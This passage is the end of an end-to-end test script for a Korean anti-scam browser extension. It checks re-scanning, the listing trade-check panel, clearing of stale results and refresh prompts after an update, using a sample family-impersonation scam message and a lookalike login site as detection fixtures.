  const redo = await open(`http://flower-shop.localhost:${PAGE_PORT}/`);
  const redoId = await lastTabReady();
  const redoSays = async (word) => {
    let said = '';
    for (let i = 0; i < 40 && !said.includes(word); i++) {
      await sleep(300);
      said = await windowText(redo);
    }
    return said.includes(word);
  };
  await offline(true);
  await evaluate(bg, `chrome.contextMenus.onClicked.dispatch({ menuItemId: 'scam-shield-check-selection', selectionText: '엄마 나 폰 고장나서 친구 폰으로 연락해. 급하게 100만 원만 이 계좌로 보내줘' }, { id: ${redoId} })`);
  const redoFailed = await redoSays('다시 검사');
  await offline(false);
  await pressInWindow(redo, '다시 검사');
  const redone = await redoSays('위험 점수');
  check('우클릭 검사: 연결이 끊기면 다시 검사할 수 있음', redoFailed && redone, `${redoFailed}, ${redone}`);

  const lateShop = await open(`http://listing.localhost:${PAGE_PORT}/products/3`);
  let latePressed = false;
  for (let i = 0; i < 20 && !latePressed; i++) {
    await sleep(200);
    latePressed = await pressInWindow(lateShop, '이 거래 검사');
  }
  const early = await evaluate(lateShop, "document.querySelector('main').innerText.includes('추천')");
  const tradeBusy = (await windowText(lateShop)).includes('결과가 나올 때까지 돈을 보내지 마세요');
  let lateText = '';
  for (let i = 0; i < 40 && !/확인이 필요|위험 점수|못했습니다/.test(lateText); i++) {
    await sleep(300);
    lateText = await windowText(lateShop);
  }
  check('거래 검사: 앞 화면의 다른 상품 대신 늦게 뜨는 글을 읽고, AI 모델만 의심한 판매 글은 경고하지 않음', early && lateText.includes('확인이 필요합니다') && (RULES_ONLY || lateText.includes('안전결제')), `${early} ${lateText.slice(0, 120)}`);

  check('거래 검사: 답을 기다리는 동안 검사 중 창', tradeBusy);
  // 화면을 새로 부르지 않고 다른 글로 옮기면 앞 글의 결과가 새 글 위에 남지 않음. 검사 도중에 옮겨도 같음
  await evaluate(lateShop, "history.pushState(null, '', '/products/4')");
  for (let i = 0; i < 15 && (await windowOpen(lateShop)); i++) await sleep(300);
  const cleared = !(await windowOpen(lateShop));
  await evaluate(lateShop, "document.querySelector('main').innerText = ''");
  let movedPressed = false;
  for (let i = 0; i < 20 && !movedPressed; i++) {
    await sleep(200);
    movedPressed = await pressInWindow(lateShop, '이 거래 검사');
  }
  const busyAgain = await windowOpen(lateShop);
  await evaluate(lateShop, "history.pushState(null, '', '/products/5'); document.querySelector('main').innerText = '자전거 팝니다 50,000원 직거래'");
  await sleep(3500);
  check('거래 검사: 다른 글로 옮기면 앞 글의 결과가 남지 않음', cleared && busyAgain && !(await windowOpen(lateShop)), `${cleared} ${busyAgain}`);

  // 확장이 업데이트된 뒤 열려 있던 탭: 눌러도 답이 없지 않고 새로고침하라고 알림. 확장을 다시 켜므로 맨 끝에 둠
  const oldShop = await open(`http://listing.localhost:${PAGE_PORT}/products/2`);
  const oldSite = await open(`http://naevr-login.localhost:${PAGE_PORT}/`);
  for (let i = 0; i < 25 && !((await windowOpen(oldSite)) && (await evaluate(oldShop, "!!document.getElementById('scam-shield-trade')"))); i++) await sleep(300);
  await sleep(300);
  await send('Extensions.loadUnpacked', { path: EXT }); // 같은 자리에 다시 올리면 업데이트와 같음
  await sleep(2000);
  await pressInWindow(oldShop, '이 거래 검사');
  if (process.env.E2E_SHOTS) {
    await light(oldShop);
    await sleep(300);
    const s = await send('Page.captureScreenshot', { format: 'png' }, oldShop);
    writeFileSync('e2e-stale.png', Buffer.from(s.result.data, 'base64'));
  }
  await pressInWindow(oldSite, '잘못된 경고예요');
  const reported = await pressInWindow(oldSite, '새로고침한 뒤 신고하세요');
  await pressInWindow(oldSite, '이 사이트 믿기');
  await pressInWindow(oldSite, '믿고 경고 끄기');
  await evaluate(oldShop, 'window.old = true');
  const told = [await pressInWindow(oldShop, '이 페이지 새로고침'), reported, await pressInWindow(oldSite, '이 페이지 새로고침')];
  let fresh = false;
  for (let i = 0; i < 25 && !fresh; i++) {
    await sleep(300);
    fresh = await evaluate(oldShop, "!window.old && !!document.getElementById('scam-shield-trade')").catch(() => false);
  }
  check('확장이 업데이트된 탭: 새로고침을 알리고 다시 됨', told.every(Boolean) && fresh, `${told}, ${fresh}`);

  // Edge는 실행 프로세스를 끝내도 브라우저가 남으므로 프로토콜로 먼저 닫음
  await Promise.race([send('Browser.close'), sleep(3000)]);
  ws.close();
} finally {
  const exited = new Promise((r) => chrome.once('exit', r));
  chrome.kill();
  page.close();
  await Promise.race([exited, sleep(5000)]);
  try {
    rmSync(profile, { recursive: true, force: true, maxRetries: 10, retryDelay: 300 });
  } catch {
    // Edge는 자식 프로세스가 잠시 파일을 붙잡고 있음. 임시 폴더라 남아도 검사 결과에는 영향이 없음
    console.warn(`임시 프로필을 지우지 못했습니다: ${profile}`);
  }
}

console.log(failures.length ? `\n실패 ${failures.length}건` : '\n모두 통과');
process.exit(failures.length ? 1 : 0);
